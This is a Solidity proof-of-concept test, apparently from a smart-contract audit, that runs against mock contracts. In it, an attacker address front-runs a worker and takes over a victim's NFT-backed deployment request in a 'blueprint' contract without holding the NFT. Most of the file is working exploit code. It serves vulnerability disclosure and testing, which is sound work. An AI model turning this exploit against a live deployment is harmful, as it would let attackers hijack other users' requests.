// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9_L08_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim;
    address attacker;
    address worker;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        victim = address(0xB0B);
        attacker = address(0xBAD);
        worker = address(0x1111);
        nft.mint(victim, 1);
        nft.mint(victim, 2);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
    }

    function _createRequest(bytes32 pid, uint256 tokenId) private returns (bytes32 reqId) {
        vm.prank(victim);
        reqId = blueprint.createAgentWithNFT(pid, "base64Proposal", address(0), "https://server", tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);
        _setup();

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");
        bytes32 req1 = _createRequest(pid1, 1);
        bytes32 req2 = _createRequest(pid2, 2);

        // Before: legitimate worker picks req1
        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid1, req1))
        );
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker front-runs and picks req2 without holding the NFT
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        // After: legitimate worker's fresh attempt on req2 reverts
        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeCall(blueprint.submitDeploymentRequest, (pid2, req2))
        );
        assertFalse(okAfter, "after probe should revert");

        // Attacker captured the NFT-backed request without owning the NFT
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker did not capture request");
        assertEq(nft.ownerOf(2), victim, "victim should still own NFT");
    }
}
